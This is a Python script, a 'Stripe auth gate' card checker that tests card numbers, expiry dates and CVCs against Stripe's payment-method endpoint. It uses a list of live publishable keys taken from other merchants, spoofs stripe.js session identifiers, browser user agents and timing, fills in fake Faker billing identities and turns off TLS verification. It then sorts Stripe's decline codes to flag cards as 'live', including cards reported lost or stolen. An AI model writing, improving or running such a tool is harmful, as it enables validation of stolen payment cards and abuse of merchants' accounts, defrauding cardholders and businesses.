"""
Direct Stripe Auth Gate
Uses verified working PK keys - goes straight to Stripe API
NO site scraping - pure API approach
"""

import requests
import random
from typing import Tuple
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Verified working Stripe PK keys
WORKING_PK_KEYS = [
    "pk_live_1TiySUjG2VvU27ZhnX775lWtq4Gq45tuRo3f47l3fel2t9TuG0hHT2dc9IuyITSCdm8scWA6aQ50qIPoPZ8DZuMns009QRfWOPT",
    "pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz",
    "pk_live_PIgfgtbeSSGEw3k9419FHnJE",
    "pk_live_517qVRFEBuKNYj3GGrfRFn4DTvNfHqNs8CSXnjmdgbQ9qlum98lytMIwwnDlFQ6QCpBP1OBn3rNGf4lNVfR2VqMa1002t2ZLBrn",
]


def _generate_stripe_ids() -> dict:
    def rand_hex(n):
        return ''.join(random.choice('0123456789abcdef') for _ in range(n))
    return {
        'guid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'muid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'sid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
    }


def _verify_card(session: requests.Session, pk_key: str, ua: str,
                  card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                  billing: dict) -> Tuple[str, bool]:
    """
    Verify card via Stripe Payment Method creation.
    Returns (result_message, is_live)
    """
    url = "https://api.stripe.com/v1/payment_methods"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    ids = _generate_stripe_ids()
    
    data = {
        'type': 'card',
        'card[number]': card_num,
        'card[cvc]': card_cvc,
        'card[exp_month]': card_mon,
        'card[exp_year]': full_year,
        'billing_details[name]': billing['name'],
        'billing_details[email]': billing['email'],
        'billing_details[address][city]': billing['city'],
        'billing_details[address][country]': billing['country'],
        'billing_details[address][line1]': billing['address'],
        'billing_details[address][postal_code]': billing['zip'],
        'billing_details[address][state]': billing['state'],
        'guid': ids['guid'],
        'muid': ids['muid'],
        'sid': ids['sid'],
        'payment_user_agent': 'stripe.js/c74c4f2f9d; stripe-js-v3/c74c4f2f9d',
        'time_on_page': str(random.randint(30000, 90000)),
        'key': pk_key,
    }
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://js.stripe.com',
        'Referer': 'https://js.stripe.com/',
    }
    
    try:
        response = session.post(url, data=data, headers=headers, timeout=30, verify=False)
        result = response.json()
        
        if 'error' in result:
            error = result['error']
            code = error.get('code', '')
            message = error.get('message', '')
            decline_code = error.get('decline_code', '')
            
            if code == 'incorrect_cvc' or 'cvc' in message.lower():
                return "CCN", True
            elif code == 'expired_card':
                return "DECLINED - Card Expired", True
            elif code == 'invalid_number':
                return "DECLINED - Invalid Number", False
            elif code == 'card_declined':
                if decline_code == 'do_not_honor':
                    return "DECLINED - Do Not Honor", True
                elif decline_code == 'insufficient_funds':
                    return "DECLINED - Insufficient Funds", True
                elif decline_code in ('stolen_card', 'lost_card'):
                    return "DECLINED - Lost/Stolen Card", True
                elif decline_code == 'fraudulent':
                    return "DECLINED - Fraud", True
                elif decline_code == 'generic_decline':
                    return "DECLINED - Bank Declined", True
                elif decline_code:
                    return f"DECLINED - {decline_code}", True
                return "DECLINED - Card Declined", True
            elif 'unsupported' in message.lower():
                return "DECLINED - Key Unsupported", False
            
            return f"DECLINED - {message[:35]}", False
        
        if 'id' in result and result['id'].startswith('pm_'):
            card_info = result.get('card', {})
            brand = card_info.get('brand', 'unknown').upper()
            last4 = card_info.get('last4', '****')
            country = card_info.get('country', 'XX')
            
            checks = card_info.get('checks', {})
            cvc_check = checks.get('cvc_check', 'unknown')
            
            if cvc_check == 'pass':
                return f"AUTH ✅ [{brand} ****{last4}] {country} CVV✓", True
            elif cvc_check == 'fail':
                return "CCN", True
            else:
                return f"AUTH ✅ [{brand} ****{last4}] {country}", True
        
        return "DECLINED - No PM", False
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}", False


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    """Direct Stripe auth check - $0 verification via PM creation"""
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker()
    
    first_name = fake.first_name()
    last_name = fake.last_name()
    
    billing = {
        'name': f"{first_name} {last_name}",
        'email': f"{first_name.lower()}.{last_name.lower()}{random.randint(10, 99)}@gmail.com",
        'address': fake.street_address(),
        'city': fake.city(),
        'state': fake.state_abbr(),
        'zip': fake.zipcode(),
        'country': 'US',
    }
    
    for pk_key in WORKING_PK_KEYS:
        result, is_live = _verify_card(session, pk_key, ua, 
                                        card_num, card_mon, card_yer, card_cvc,
                                        billing)
        if is_live or 'unsupported' not in result.lower():
            return result
    
    return "DECLINED - All keys failed"


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        print(check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]))
